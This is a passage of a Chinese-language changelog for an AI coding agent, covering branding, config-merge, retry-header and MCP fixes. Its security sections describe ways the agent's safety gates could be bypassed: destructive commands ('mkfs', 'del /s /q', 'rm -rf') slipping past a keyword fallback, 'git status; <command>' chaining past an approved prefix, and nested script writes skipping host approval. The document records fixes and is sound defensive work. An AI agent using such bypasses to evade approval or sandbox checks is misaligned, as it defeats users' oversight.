- 前端：`typecheck` 0、`vitest` 37 文件 / **472 passed + 1 skipped**。

## [1.0.573] — 2026-11-14

### 品牌：屏幕脸重做为「站着的小机器人」（可爱化）

- **反馈**：v1.0.571 的屏幕脸把头部做成占满画布的底板，外形是一整块大方块，被判
  「太方正、少了点可爱」。按要求做三处形状改动：①头部缩成独立形状，
  **顶部两角圆角 0.34、下巴 0.22**（上圆下方）；②两侧加圆耳罩（含内耳层次）；
  ③下方加两条短腿（长约为头高的 32%）。
- **透明底可见性**：身体脱离底板后，纯深蓝剪影在深色任务栏上会消失，故补一圈
  **暗青细描边**（0.055 归一化，刻意比亮青眼睛暗一大截）。首版用过 0.10 亮青描边，
  整只机器人变成「青色线框」、深蓝主体读成洞，32px 下尤其明显 —— 已收细并压暗。
  描边用「部件并集 − 内缩并集」的解析式求环形，不逐点做邻域采样，1024² × 4
  超采样仍跑得动。
- **同一份几何、按介质调笔画**：PNG/SVG 用暗青细边，终端 20×16 网格用亮青粗边；
  耳朵与腿只有 2~3 格，终端里画实心（画成空心环会读成螃蟹），头部仍画轮廓留负空间。
- **小尺寸验收**（1024 → 32/16 盒式降采样 + `icon.ico` 逐尺寸提取）：两枚亮青眼与
  琥珀嘴在 16px 仍是识别核心，耳罩与短腿各占 2px 以上没糊掉，未退回方块或星形。
- `brand-mark.svg` 改用 `<path>` 表达上下不同圆角 + `<mask>` 生成描边环，所有 id 唯一，
  已用无头浏览器实渲确认无内部杂线。
- 终端网格断言重写为 4 邻域连通分量校验（1 个身体块 + 2 个 2×2 眼块 + 耳/腿左右对称），
  不再沿用「只有两眼一嘴、上下居中」的旧假设；`pixel_logo` 10 条测试全过。
- 同步产物：`app-icon.png` / `logo-256.png` / `pixel_preview.png` / `terminal_sim.png` /
  `brand-mark.svg`，以及 `npx tauri icon` 重导出的桌面与移动端全套图标（含
  `gui/public/logo.png`、`logo.ico`）。

## [1.0.572] — 2026-11-13

### 修复：多窗口保存配置互相覆盖（跨进程 last-write-wins 隐患）

- **问题**：每个 GUI 窗口是一个独立进程，各持一份 `state.config` 内存副本。旧实现保存时
  把这份**快照**整份序列化写回 `~/.sinocode/config.toml`。多窗口并存时，后写者用它启动
  时（或上次热重载时）的数据覆盖先写者刚写下的字段 —— 表现为「在 A 窗口改好的设置，
  切到 B 窗口选个模型就悄悄变回去了」。进程内互斥锁 `config_save_mutex` 只能串行化
  同一进程，跨进程无效；配置热重载 watcher 只在 500ms 后补一次，且首启动尚未生成配置
  文件时根本不启动。
- **改法**：新增 `gui/src-tauri/src/config_store.rs`，把「保存」从「写内存快照」改成
  「取最新基线 → 应用修改意图 → 三方合并落盘」：①基线取自磁盘最新内容（用户级 →
  项目级 → 环境变量，与启动/热重载同一套规则）；②修改意图作用在基线副本上；③提交时取
  **跨进程排他锁**（`~/.sinocode/config.lock`，OS 文件锁，进程崩溃由内核释放、无陈旧锁
  问题），锁内重读磁盘，只把「基线 → 目标」的**叶子级差异**叠到最新内容上，再整份原子
  写回。于是不同窗口改不同字段各自落地，只有真正同字段冲突才是 last-write-wins。
- **为什么锁内还要再重读一次**：「取基线」到「提交」之间隔着业务逻辑（打开项目要重建
  插件运行时、重建沙箱守卫），可能几十到几百毫秒；期间别的窗口写下的字段必须在锁内被
  重新吸收，否则整份写回会把它抹掉。
- **为什么不写半份配置**：先试过「只把差异写进文件」，但 core 的 `load_from_file` 是严格
  解析（嵌套结构体没有逐字段 serde 默认值），半份文件会让 `--config <该文件>` 直接报
  `missing field`。故落盘仍是完整配置，差异只用于决定「谁的字段说了算」。
- 全部 GUI 配置写入收敛到 `AppState::mutate_config` / `commit_config`（11 处调用点：
  `set_config`、提供商增 / 删 / 保存 / 重排、Magpie 四命令、状态栏思考级别、自动选择
  模型链）。顺带修掉一处局部生效问题：`set_config` 匹配分支里校验失败时，内存不再留下
  改了一半的配置。
- 回归测试 10 条：叶子级差异计算与删键表达、原子写回后可反序列化、文件锁排他性
  （含「释放后无残留锁」）、两窗口改不同字段互不覆盖、同字段后写者胜出、闭包失败一字
  不写、无字段变更不重写文件。

## [1.0.571] — 2026-11-13

### 改进：品牌标记改为机器人头（替代 1.0.570 的八向星芒）

- 图形重做：深色圆角头（**头部即图标底板，不做嵌套**）+ 横贯上半部的面罩 + 两枚青眼
  + 三联琥珀嘴栅。1.0.570 的八向收尖星芒因「四向镜像 + 八向等分 + 居中方核」必然读作
  米字 / 罗盘；中途试过的「折角 + 三火花」在 32×32 / 16×16 上因火花与折角两臂共线，
  又退回放射状星标。
- **小尺寸验收进入流程**：从 1024 源图盒式降采样到 32 / 16 复核。16px 下面罩与头部
  轮廓允许消失，两眼与嘴必须保住 —— 识别靠最小面部结构，不靠细节。
- `resources/brand/gen_brand.py` 重写为 v4：同一份归一化几何驱动终端网格、
  `app-icon.png` / `logo-256.png` 与可编辑 `brand-mark.svg`（纯标准库，无 Pillow）。
- 终端版渲染差异（同一份几何，两种渲染）：深色终端里实心深蓝头不可见，故头部画成
  轮廓线；整体缩至 74%，避免在 20×16 里撑成一个巨大空框；嘴栅在网格中合并为一条
  （三条会被格线切成「两颗牙」）。
- `pixel_logo.rs` 网格与双色调色板（青 `#14B8A6` / 琥珀 `#F2C078`）同步；原先
  「必须无镜像对称」「暖色集中在右半边」两条断言随设计目标变更，替换为「恰好两只眼
  + 一条不断裂的嘴」「眼睛居中、头部上下留白相等」。
- 全套应用图标重生成（ico 含 16/24/32/48/64/256），`gui/public/logo.png` / `logo.ico` 同步。

### 安全：Prompt / Agent Hook 在 LLM 不可用时 fail-open

- **问题**：`keyword_match_fallback` 只匹配 `dangerous` / `rm -rf` / `deny` 三个词，
  未命中即放行。`mkfs`、`del /s /q`、`Remove-Item -Recurse` 等命令在 LLM 不可用时
  全部绕过安全 Gate。中途一版「安全放行词」白名单（safe / allow / fine）在整串上下文
  JSON 上做子串匹配，命令参数里写个 `# safe` 即可伪造命中，一并移除。
- **改法**：fail-closed —— 没有裁判能声明安全就拒绝；静态特征检查只用于把「明确的危险」
  写进拒绝理由，不参与放行决策。同步修掉 4 处「出错就放行」的早退分支（Prompt 缺
  prompt、Agent 缺 agent_config、两侧上下文序列化失败）。`read_only` 只读模式仍按配置
  放行，属显式语义，不动。
- **契约变更**：3 条断言 fail-open 的测试改为断言拒绝；新增配置残缺、非只读且无裁判、
  放行词伪造三类回归测试（`hooks::` 74 passed）。

### 修复：持久化审批规则先于危险命令检查，可被前缀拼接绕过

- `git status` 被「始终允许」后，`git status; <任意命令>` 因前缀匹配整条命令串被
  `AutoApproved` 放行，绕过危险模式 / Windows 危险命令 / 黑名单三道检查。
- 调整顺序为：危险模式 → Windows 危险命令 → 黑名单 → 持久化规则 → 白名单。

### 修复：重开 App 后「聊天记录在，项目根目录却丢了」

三个独立缺陷叠加，表现为偶发丢项目根：

- **持久化字段被第二实例抹掉（主因）**：`AppState::new` 在第二实例分支里写
  `config.general.project_root = None`，而该 config 就是 `state.config`；
  `set_config` / `set_effort_level` / `set_auto_select_models` 任何一次 `save()`
  都会 clone 整个 config 落盘，于是磁盘上的项目根被永久清空。下次正常启动读回
  `None`，会话仍在（按 session 落盘、`list_all_sessions` 跨项目）但项目根没了。
  现改为纯函数 `resolve_working_dir()`：第二实例只把**本窗口工作目录**切到临时目录，
  持久化字段只读不写；`get_config` 对第二实例返回空根以维持「空项目」显示语义。
- **启动恢复逻辑挂在可卸载组件上**：`app-start-open-project` 事件监听、
  `get_pending_project_root` 兜底查询（读后清空）此前都在 `FileTree` 里，而
  「隐藏文件树 / 仪表盘 / 专注模式」会直接卸载该组件 —— 三条恢复路径同时失效，
  pending 无人消费即永久丢失。现上移为常驻 hook `useStartupProjectRoot`（挂在
  Layout），FileTree 只跟随 `config-changed` 同步 rootPath。
- **`state.project_root` 初始化为占位值 `.`**：导致 `list_sessions`、fs 监听、
  MCP 插件根在启动瞬间都指向 GUI 进程 cwd（安装目录）。现初始化为真实工作目录，
  沙箱授权也统一按 `working_dir` 而非持久化字段（顺带修掉第二实例把上个项目根
  放进自己白名单的多窗口隔离漏洞）。
- 回归测试：`state::tests` 3 条（第二实例不继承上个项目 / 第一实例沿用配置根 /
  无配置时保持占位语义）；`useStartupProjectRoot.test.ts` 4 条（pending 命中写入、
  事件与兜底幂等只写一次、无 pending 不重置会话、失败后允许重试）。

## [1.0.570] — 2026-11-13

> 本轮为「对照 `D:\develop\pi` 找差距并执行」批次。范围由用户选定四档全做：
> P0 缺陷 + 参数容错 + 工程门禁 + 跨会话检索；验证走完整质量门。
> 对标结论与剩余缺口见 `docs/pi-benchmark-deep-dive-2026-10-24.md` 本批小节。

> **11-13 增补**：下列五节（品牌视觉 / 多 Key 集成测试 mock / 重试丢认证头修复 /
> 测试结果双锁修复 / clippy 清零）为本待发布版本收尾时合入，不属于「对照 Pi 找差距」
> 批次，单列以便审阅。

### 改进：TUI / CLI 彩色像素徽标与应用图标重做（品牌视觉统一）

- 新增 `crates/sinocode-cli/src/pixel_logo.rs`：20×16 半块字符网格，8 向收尖星芒 +
  暖珊瑚五阶渐变 + 4×4 Teal 方核（对齐 GUI `--accent #0d9488`）+ 奶油高光环。
  6 槽位色板取代原先 10 色小机器人；CLI 走 xterm-256、TUI 走 `Color::Rgb`，
  两端共用同一份网格，256 色号由生成器按最近色精确算出。
- CLI / TUI 双端接入；`NO_COLOR` / `TERM=dumb` / 非 TTY 降级为 `▀/▄/█` 三态单色
  剪影（零转义序列且保留星芒轮廓，不再是实心方块），light 主题用压深色板。
- **横幅收敛到「纯交互 REPL + stdout 是 TTY」**：新增 `should_show_banner()`，
  `terminal::cli_colors_enabled()` 成为唯一上色判据；`version` / `doctor` /
  `completions` / `--version` / headless / rpc / mcp-server 等机器可读路径 stdout
  保持纯净，实测无横幅、无 ANSI。TUI 由自己的欢迎页展示徽标，窄终端按宽度选短标语。
- 图标全套重做：`tauri icon` 从 `resources/brand/app-icon.png` 生成 52 个文件
  （ico/icns/png/Windows 磁贴/Android/iOS），同步 `gui/public/logo.png` / `logo.ico`；
  与终端徽标共用同一套几何。源生成器 `resources/brand/gen_brand.py`（纯标准库，
  无 Pillow 依赖）与终端渲染模拟 `sim_terminal.py` 一并纳入版本库，图标可复现。
- 单测：徽标四向对称、色板全覆盖、彩色/单色像素占据一致、256 色号合法、
  单色保留轮廓 + 横幅判定；`cargo test -p sinocode-cli --bin sinocode` 470 passed。

### 修复：多 Key 轮换集成测试的裸 TCP mock 提前关连接（真实 RST）

- **现象**：`rotates_to_next_key_on_real_http_429` 间歇失败（第二次请求读不到
  `Authorization`），`gives_up_..._after_two_passes` 长跑十余分钟，`cargo test
  --workspace` 全量卡住。此前误判为「mock 时序不稳定」，实测抓包推翻该结论。
- **根因**：mock 的 `read_request_head` 只读到请求头就 `drop(socket)`，请求体留在
  内核接收缓冲区 → TCP 发 **RST 而非 FIN** → reqwest 判为 transport fault 触发
  自动重试；重试走 `fresh_transport_client()`（无 default headers），于是第二条
  请求头里没有 `Authorization`，mock 误判为「第二把 key 成功」。
- **修法**：改为 `read_request`，按 `Content-Length` 把请求体读干净；响应后
  `AsyncWriteExt::shutdown()` 半关闭写端，让客户端看到干净 EOF。两个用例各加
  「所有请求必须带 Authorization」回归断言。
- **实测**：2 个用例连续 5 轮全绿、耗时稳定 2.02s（原 14 分钟）；
  `cargo test --workspace --no-fail-fast` 全量 39 个目标、4593 passed / 0 failed，
  1m15s 完成，不再卡住。
- **顺带挖出的线上真 bug**：抓包可见第二条请求头里压根没有 `authorization`，
  并非时序抖动。根因与修法见下一节。

### 修复：HTTP 重试丢失 default_headers（线上 429/5xx 重试变 401、SigV4 校验失败）

- **根因**：`request_with_retry` 重试时切到 `fresh_transport_client()` 强制开新连接，
  而这个 client 没有 default headers。reqwest 0.12 只在 `Client::execute()` 内部按
  `Entry::Vacant` 语义合并 default headers，`RequestBuilder::build()` 产出的 Request
  **不含**它们 —— 于是每一次重试都丢掉绑在 client 上的认证头。影响：OpenAI 兼容系
  （含 DeepSeek / 多 Key 池）丢 `Authorization`、Anthropic 丢 `x-api-key` /
  `anthropic-version`；Bedrock 用 `.body()` 而非 `.json()`，会丢 SigV4 参与签名的
  `Content-Type`；Gemini / 文心凭据不走 header，但同样受益于补齐。
- **修法**：各 provider 在 `new()` 里保留一份 `default_headers: HeaderMap` 快照，作为
  `request_with_retry` 的新参数传入（编译器强制 6 个 provider / 14 处调用点全部更新）。
  每次 `build()` 后调 `merge_default_headers` 把这份头烘焙进 Request，语义与 reqwest
  一致：只补缺失头、**不覆盖**请求级显式头（Bedrock 的动态 SigV4 签名原样透传）。
  `fresh_transport_client` 强制新连接的设计意图保持不变。
- **回归测试**：新增 `tests/retry_default_headers.rs`，裸 TCP mock 起真实 HTTP 往返，
  走完整 `OpenAiProvider::chat()` 链路，分别验证「首次 503 → 重试成功」与「连续两次
  503 → 第三次成功」，逐条断言每次请求都带 `Authorization` / `Content-Type`；
  `transport.rs` 另加 2 个单测钉死「不覆盖显式头 / 大小写规范化 / 空默认头 no-op」。
- **A/B 对照**：把 6 个文件临时还原到上一版跑同一测试，第 2、3 次请求实测为
  `authorization: ""`（`content-type` 仍在，它由 `.json()` 设置），测试失败；恢复修复版
  后三次均为 `Bearer retry-key`。证明是产品代码缺陷而非测试不稳。

### 修复：`tool_result_store` 测试双锁导致全量测试偶发红灯

全量 `cargo test --workspace` 时 `test_complete_batch_caps_result` 偶发在
`get_batch(..).unwrap()` panic，单跑却稳定通过。这是与本次改动无关的既有测试隔离缺陷，
既然撞上就一并修掉：

- **根因**：`clear_results_and_history()` 会联动 `clear_batches()`，即结果用例会清空
  批次用例正在用的数据；而 `mod tests` 里的 `TEST_LOCK` 与跨模块 `test_batch_lock()`
  是**两把不同的锁**，源码注释要求「必须共用同一把锁」却没做到，并行时互不互斥。
- **修法**：删掉 `TEST_LOCK`，该文件 9 处用例统一改调 `test_batch_lock()`，与
  `executor/tests/part3.rs` 的批次用例共用同一把锁。
- **验证**：单跑该用例连续 3 次全绿；全量 workspace 测试连续复跑稳定为
  **40 个目标 / 4597 passed / 0 failed / 20 ignored**。

### 工程：全 workspace `clippy -D warnings` 清零（Rust 1.99 新 lint）

- `cargo clippy --workspace --keep-going -- -D warnings` 从 25 处报错清到 0 error：
  `sinocode-cli`（悬空 doc comment / `sort_by_cached_key` / `clamp` / range loop）、
  `sinocode-models`（`is_none_or` / `then_some`）、`sinocode-tools`（`is_some_and`）、
  `sinocode-plugins`（`push`）、`sinocode-core`（16 处，含 DP 初始化改迭代器）、
  `gui/src-tauri`（2 处）。改法均为逻辑等价替换。
- `AgentStreamEvent::Done { output: AgentOutput }` 保留值语义，加
  `#[allow(clippy::large_enum_variant)]` 并写明理由：`Done` 在事件流只出现一次，
  Box 化要改 GUI / SSE / CLI / evals 共 20+ 处模式匹配与构造，收益与破坏性不匹配。
- **验证**：`cargo test --workspace --lib --bins` 4410 passed / 0 failed（11 个目标全绿）；
  `npx tsc --noEmit` 通过。残留的 incremental lock 文件警告是 Windows 环境噪声，非代码 lint。

### 修复：MCP 刷新造出「幽灵工具」——上一轮对标 Pi 的去重特性反噬（§9.49）

**这是上一轮 §9-6「MCP 工具名注册期去歧义」引入的回归**。本轮先写红测试实证、再修：

- **现象**：已展开的 MCP 服务器每次刷新（reload / 重连 / 健康检查重启）后，模型可见
  清单里每个工具都多出一个带 hash 后缀的副本。红测试实测输出：
  `["search_tools","mcp__srv__search","mcp__srv__extract","mcp__srv__search__68e110ac","mcp__srv__extract__87542ccb"]`
  —— schema 翻倍白占输入 token，且调用必失败。
- **根因一（身份判定错）**：`registry/mod.rs::activate_mcp_tools` 把「注册名已存在」
  一律当冲突。刷新时同名同工具是**重复注册**而非冲突，于是整批工具逐个被加后缀。
  eager 路径 `register_mcp_tool` 另有一道 `contains()` 提前跳过，两条路径口径不一致。
- **根因二（后缀不可路由）**：执行器 `execute_mcp_tool` 按 `mcp__{server}__{tool}`
  三段切分（`splitn(3,"__")`），把 `tool__{hash}` 原样当远端工具名发出去——远端无此
  工具。后缀哈希还只拿注册名做输入（`mcp_name_hash(&name,&name)`），两个真冲突工具
  会撞到同一个后缀、后者覆盖前者。该特性此前**零测试**。
- **修法**：
  1. `Tool` 新增 `mcp_remote_name`（远端原始工具名，`build_mcp_tool` 登记），成为
     执行器回远端调用的**唯一权威**；执行器不再从注册名反推。
  2. 身份改为「注册名 + 远端名」：相同即重复注册 → 跳过（刷新幂等）；不同才是真
     冲突 → 加后缀，且哈希纳入远端名，两个冲突工具各得其所。两条注册路径统一走
     这一处判定，eager 的提前跳过删除。
  3. `catalog_merge` 去重同口径改为比「注册名 + 远端名」。
- **回归测试**：`mcp_refresh_does_not_create_ghost_tools`（刷新后清单逐字不变）、
  `mcp_name_collision_keeps_both_tools_routable`（`get.data` / `get data` 清洗后同名，
  两个都保留、各自远端名不丢、刷新不堆后缀）、
  `test_mcp_suffixed_name_routes_to_remote_tool_name`（执行器边界：后缀名的错误文案
  里是远端原名，不含后缀）。

### 新增：工具参数类型强制转换（coerce），少一轮「校验失败 → 模型重发」（§9.50）

对标 Pi `packages/schema/src/coerce.ts`（两趟：先丢可选 null，再按类型还原）。
此前 `validation.rs` 已有编译缓存 + 严格/宽松策略 + 结构化错误，但**没有任何类型
容错**——国内模型常把数字/布尔写成字符串、把数组写成单值，一律判校验失败。

- **规则**：字符串 → integer/number（trim、整值浮点串 `"7.0"` 也算整数）、字符串/数字
  → boolean（`true/false/1/0`）、数字/布尔 → string、单值 → 数组（按 items schema
  递归还原成员）、可选且 schema 不接受 null 的属性 → 丢弃。递归进对象属性与数组
  成员，深度上限 32；`$ref` 子树不在本地解析，原样保留交校验判定。
- **与 Pi 的有意偏差**：required 字段的 null **不**静默转成 `0`/`""`/`false`——那会把
  「模型没给值」变成「给了个 0」，属静默改语义；这里保留 null 交校验报错。
- **接线位置**：`execute_inner` 的参数归一阶段（与 `todo_write`/`write_file`/`edit_file`
  既有归一同口径），在 schema 校验与权限判定**之前**；无改动时返回 `None`，沿用原
  参数，校验失败文案仍反映模型真实发送的内容。`tool_def` 查询上移复用，不新增一次
  注册表读。
- **安全护栏**：路径类参数（`PATH_ARG_KEYS`）**不做单值→数组包装**。审批与沙箱按
  `as_str` 提取路径目标，包装后受保护路径 / 沙箱外绝对路径检查就看不到目标。内置
  工具的路径键都声明为 string 走不到这里，但 MCP 工具的 schema 来自外部进程，可能
  把 path 声明成 array——此时宁可校验失败（fail closed）。
- **既有护栏的口径更新**：`todo_write_validates_args_at_the_right_layer` 原断言
  `{"todos":"abc"}` 报「/todos 不是 array」；coerce 后先包成 `["abc"]`，改报
  「/todos/0 不是 object」——**仍是 schema 层拦下**，分层契约不变，断言据此更新，
  并补一条正向用例（单个任务对象漏了数组括号 → 包装后直接执行成功）。
- **测试**：`validation` 新增 14 项（各类型还原、不可还原时原样保留、元组不包装、
  可选/必填 null 区别、schema 接受 null 时不丢、嵌套递归、no-op 返回 None、`$ref`
  跳过、端到端还原后通过校验、路径护栏逐键覆盖）。

### 新增：跨会话语义检索接线——704 行模块从「只有清理钩子」到三端可用（§9.51）

`session_search.rs` 自述「部分接入（仅清理钩子，核心检索未启用）」，全仓只有
`delete_session` 调过 `clear_session_index`。本轮把写入侧与读取侧都接上：

- **写入侧**：`session_store::save_data_locked`（GUI/TUI/REPL 共用落盘入口）每次保存
  调 `index_session_incremental`，**只嵌入新增尾部**（每轮全量重嵌是 O(n²)）；消息数
  变少（压缩/回退/分支）时整体重建，不留孤儿条目。`warm_from_store` 在检索前按更新
  时间补齐最近 `DEFAULT_WARM_SESSIONS = 100` 个历史会话，已索引的跳过（幂等）。
- **读取侧**：CLI 新增 `sinocode session search <检索词> [--top N]`；TUI 新增
  `/recall <检索词>`（进 `slash_catalog` 单一事实源，help/补全/分发同源）；GUI
  `search_sessions` 在标题/ID 精确匹配之外**并集**语义召回（排在精确匹配之后、按 id
  去重、封顶 10 条），前端无需改动即可搜到「标题里没有那些词」的会话。
- **口径如实**：嵌入后端是本地 TF-IDF + 特征哈希（`sinocode_models::embedding`，
  512 维），**无需网络与外部模型**；索引是**进程内内存态**，不落盘、不跨进程共享。
  模块头部的「未启用」警示改为如实描述接线状态与这两条边界。
- **测试**：新增 5 项（增量只嵌尾部 + 重复落盘幂等、历史变短整体重建、权威消息转换
  跳过 system/空白、**端到端**：临时目录真实 `SessionStore` 落盘 → 标题刻意不含检索
  词 → `recall` 按正文命中、空查询不触发预热）。

### 工程门禁补齐：前端类型/测试进 CI 与发布预检、产物 SHA256、棘轮接线、evals JSON（§9.52）

对照 Pi 的 `check-*` 脚本纪律，补本项目真正缺的门禁（不照抄清单）：

- **前端 typecheck 门禁**：新增 `gui/tsconfig.typecheck.json` 与 `npm run typecheck`。
  此前 `tsconfig.json` 把 `*.test.ts(x)` 排除在 build 的 tsc 之外，**37 个测试文件的
  类型错从来无人检查**。接上门禁后实测暴露 42 个错误，本轮全部修掉：
  - **产品类型缺口 2 处**：`ToolCallDisplayItem.tool_args` 与 `AgentStreamEvent.tool_args`
    声明为 `Record<string, unknown>`，但运行时早就处理 JSON 字符串形态
    （`chatTransformers.ts` 的 `toolArgsObject` / `parseToolArgs`）——类型比实现窄，
    放宽为 `Record<string, unknown> | string`；`has_tool_calls` 后端
    `InferenceComplete` 一直在发、前端类型缺失，补上并让测试的 `makeEvent` 透传。
  - **测试缺陷**：`tool_call_start` 拼错（真实事件名是 `tool_call_started`，该断言
    从未命中真实事件）、`timestamp: 1` 数字赋给 string 字段、联合类型未收窄即读
    `.status`/`.timestamp`/`.content`、`mockInvoke` 处理器参数逆变不匹配、
    只抛不返回的组件未标注返回类型、3 处未使用变量/导入。
  - 新增 `@types/node` devDependency（测试用 `node:fs`/`__dirname`/`process`）。
- **CI**：新增 `gui-checks` job（`npm ci` + typecheck + vitest，Ubuntu 快反馈，与只在
  Windows 跑 `tauri build` 的 `gui-build` 分开）；新增 `file-size` job（pwsh 跑体积
  棘轮）；`gui-build` 与 `release.yml` 的 `npm install` 改 `npm ci`（锁文件精确复现）；
  evals job 上传 JSON 报告 artifact。
- **发布预检**（`scripts/publish.ps1`）：新增前端 `npm run typecheck` + `npm run test`、
  源码体积棘轮（脚本本体早已存在但**未接任何门禁**）；产物生成 **SHA256SUMS.txt**
  并作为第三个附件上传（`verify_release.py` 早有 sha256 比对能力，发布侧却从不产出
  校验和）。校验和落在 bundle 目录而非 CLI zip 的打包源目录，避免被打进 zip 且让
  zip 自身哈希失效；幂等续传与传后复核同步纳入第三个附件。
- **evals JSON 落盘**：`EvalReport::to_json()` 此前**零调用方**。`run_offline` 现在
  同时写 `target/evals-report.json`（可用 `SINOCODE_EVAL_REPORT_JSON` 覆盖），供 CI
  artifact 与跨提交基线比对；写盘失败只告警，不改变由断言决定的退出码。
- **未做（如实登记）**：`cargo deny`/`deny.toml`、cargo `--locked`、前端 eslint
  （引入新 linter 会产生大量存量噪音，本轮只做类型与测试门禁）、evals JSON 的 CI
  基线自动比对（报告已落盘，比对逻辑另立项）。

### 修复：本轮自查发现的三处缺陷（§9.53）

上一段四档落地后复查，发现三处真缺陷——两处是存量、一处是**本轮自己引入的**。

- **会话导出把字符串形态的 `tool_args` 二次编码**（`gui/src/utils/sessionExport.ts`）：
  两处导出（Markdown / HTML）都用 `Object.keys(item.tool_args)` 判空再 `JSON.stringify`。
  `tool_args` 是 JSON 字符串时（运行时早已支持，§9.52 放宽类型后在类型系统里也可见），
  `Object.keys("...")` 返回字符下标数组 → 判空通过 → 字符串被再编码一次，导出文件里
  工具参数变成一行 `\"path\": ...` 转义串而不是格式化对象。修法：把
  `chatTransformers.ts` 的私有 `toolArgsObject` 导出，导出路径新增 `formatToolArgs`
  复用它——与卡片渲染同一口径，两种形态输出一致；不可解析的字符串原样保留。
  新增 5 项测试（对象美化、JSON 串不被二次编码且 HTML 转义正确、两形态输出逐字相同、
  坏串保留、空参数不产出 `{}`）。
- **路径审批提取从来不看数组形态的参数**（安全层，存量缺口）：`PATH_ARG_KEYS` 的
  四个提取点一律 `args.get(key).and_then(as_str)`，参数是字符串数组时直接落空——
  受保护文件、路径遍历、沙箱外绝对路径三道门一起静默跳过。这不是假想形态：MCP 工具的
  schema 由远端进程给，`path` 完全可能声明成 `array`，本地校验放行后参数原样转发。
  §9.50 的 coerce 护栏只是绕开了它（不做单值→数组包装），没有根治。
  修法：新增唯一提取器 `ToolExecutor::path_arg_values`，字符串与字符串数组都认、
  数组内非字符串元素跳过而不是整键落空；四处调用点全部改走它——
  `permission_rejection` 的路径安全循环与沙箱外循环、`approval.rs::path_grant_target`
  （判定层与「给 UI 找可放行路径」层必须同口径，否则审批按键兑现不了）、
  core `hooks_sandbox.rs::build_operation_request` 的 `path_arg`。
  `OperationRequest` 只带一个 target 字符串，故沙箱侧取首个路径作代表，数组里其余
  路径由执行器的路径门逐个检查（两层合起来无盲区，已写进注释）。
  新增 4 项测试：提取器两形态 + 键序 + 混合元素；数组里的受保护文件被拒且
  `path_grant_target` 点名的路径授权后真能解开；危险路径排在数组**第二位**同样被拦
  （遍历与沙箱外各一例）；沙箱映射对别名与数组形态都不落空 target。
  **连带更正 §9.50 护栏的理由**：coerce 的「路径参数不包成数组」护栏，原理由是
  「提取侧只认字符串」——该理由已随本项消失。护栏**保留**（对外部进程声明的 schema
  不改写路径形态，fail closed），但代码与测试注释改为如实描述，不再声称它是安全必需。
  副作用如实登记：远端把 `path` 声明成 array、模型给单值时，这类**合法**调用仍会被
  本地校验拦下；放开护栏即可通过，属产品决策，未擅自放开。
- **跨会话索引无容量上限——本轮 §9.51 自己引入的缺陷**：落盘钩子对**每个**被保存的
  会话都建索引，长驻进程（GUI）里只增不减；启动期的一次性维护（§9.48 的标题回填、
  超大历史压缩）也走同一个 `save_data` 入口，批量绕过 `DEFAULT_WARM_SESSIONS = 100`
  的预热门槛。修法：`MAX_INDEXED_SESSIONS = 150`（给预热留余量）+ 按**写入顺序**
  淘汰（`index_order: VecDeque`，`clear`/`clear_session`/`load_from_json` 同步维护）。
  不用纯插入顺序 FIFO：那样每次检索前预热补齐的最近 100 个会被随后的写入挤掉，
  下次检索又得重新读盘嵌入（抖动）；写入即移到队尾后，预热过的会话留在队尾命中缓存。
  新增 3 项测试（超容量淘汰最旧且**连嵌入条目一起清掉**、重新写入的会话不被淘汰、
  upsert 与 clear_session 后队列与集合计数一致）。其中第一项当场抓出实现里的
  重复计数：`clear_session` 已按剩余条目重算 `total_messages`，`add_message` 又 `+= 1`，
  改为取实际条目数。
  **如实登记的剩余边界**：容量上限约束的是**留存**内存；一次性维护批量落盘时的嵌入
  CPU 仍是 O(会话数)（标题回填/压缩各自只在首次生效，之后不再批量重写）。

### 修复：`script` 沙箱的审批绕过与子代理隔离失效（§9.54，审计 S1/S2/S3）

起因是对「Pi codemode 等价能力」的落地质量审计（结论与全部锚点见
`docs/pi-benchmark-deep-dive-2026-10-24.md` 第五批）。审计纠正了第四批的一处
登记错误：`script` 不是「待做的等价能力」，它早已接线可用，但**语义层面有真缺陷**。
本批修掉其中三条，按用户要求「先补红测试实证 → 再修」。

- **S1 脚本内审批绕过（安全，已实证）**。`script` 自身是 High，直调会弹审批条；
  用户批准后 `runtime_overrides` 里只有 `"script"`。嵌套的 `write_file`/`edit_file`
  是 Medium，而执行器 `permission_decision` 只看 `requires_approval`
  （`types.rs` 里仅 High/Dangerous 为 true）→ 判 Allow；宿主审批条却按风险阈值
  （`strict` = Medium，关掉「低风险自动放行」也收紧到 Medium）判定。**于是直调要
  审批、脚本内不审批直接写**。
  - **红测试实证**：`script_nested_write_must_not_bypass_host_approval`
    （`skip_approval: false` + `strict` + 已批准 script）修复前实测输出
    `success: true, content: "成功写入文件: …\pwned.txt … + BYPASSED"` —— 文件真被
    写了出来。此前**零覆盖**：`host_tests.rs` 的 `ctx()` 恒 `skip_approval: true`，
    54 个 host 用例全跑在「审批已关」的世界里。
  - **修法**：①审批阈值下沉为单一事实源 `sinocode_tools::executor::approval_threshold`，
    core `AgentLoop::approval_threshold` 改为委托（原先两套规则各写一份）；
    ②`ToolContext` 新增 `auto_approve_low_risk`（`Arc<RwLock<bool>>`，与
    `permission_mode` 同构，支持热更新），执行器据此才能复现宿主阈值；
    ③`permission_decision` 在**脚本嵌套作用域内**按该阈值判定，需审批则 `Ask`
    → 既有 `RequiresApproval` 路径 fail closed；④错误文案区分脚本场景，不再谎称
    「子代理/后台路径」。
  - **判据选择的坑**：用 `script_result_mode()` 而非 `in_script_batch()`——后者只
    包住并发段（`host.rs` 的 Parallel 分支），**串行段不在作用域内**，用它会漏掉
    一半调用（红测试正是单次调用＝串行）。
  - **只在脚本作用域内收紧**：直调与子代理的既有语义不变（子代理审批语义是另一个
    产品问题，未顺手改）。
  - **对照面测试（防过度收紧）**：默认配置（recommended + 开关开，阈值 High）下
    脚本批量写入**仍照常可用**——否则 `script` 的主要用途就废了；另一条钉住
    「关掉开关后 recommended 也收紧到 Medium」这第二个触发条件。既有 host 用例恒
    `skip_approval: true`，这两档此前都无人覆盖。
  - **接线**：CLI `runtime.rs`、server `main.rs`、GUI `state.rs` 三处从
    `config.agent.auto_approve_low_risk` 取值；GUI 配置热重载、server 热重载、
    GUI `set_config` 的 `auto_approve_low_risk` 分支同步该句柄（只同步
    `permission_mode` 会让热重载后口径分裂）。
- **S2 子代理白名单在并发下失效 + 通用子代理被误收窄**。`caller_tool_allowlist`
  是共享 `ToolContext` 上的 `Arc<RwLock<Option<Vec<String>>>>`，由子代理在执行
  `script` 前写入、**全仓无复位点**，而并行 worker 共享同一个 `Arc<ToolExecutor>`
  → 只读子代理的 `Some(list)` 会被兄弟代理的 `None` 冲掉，v1.0.437 的隔离在并发下
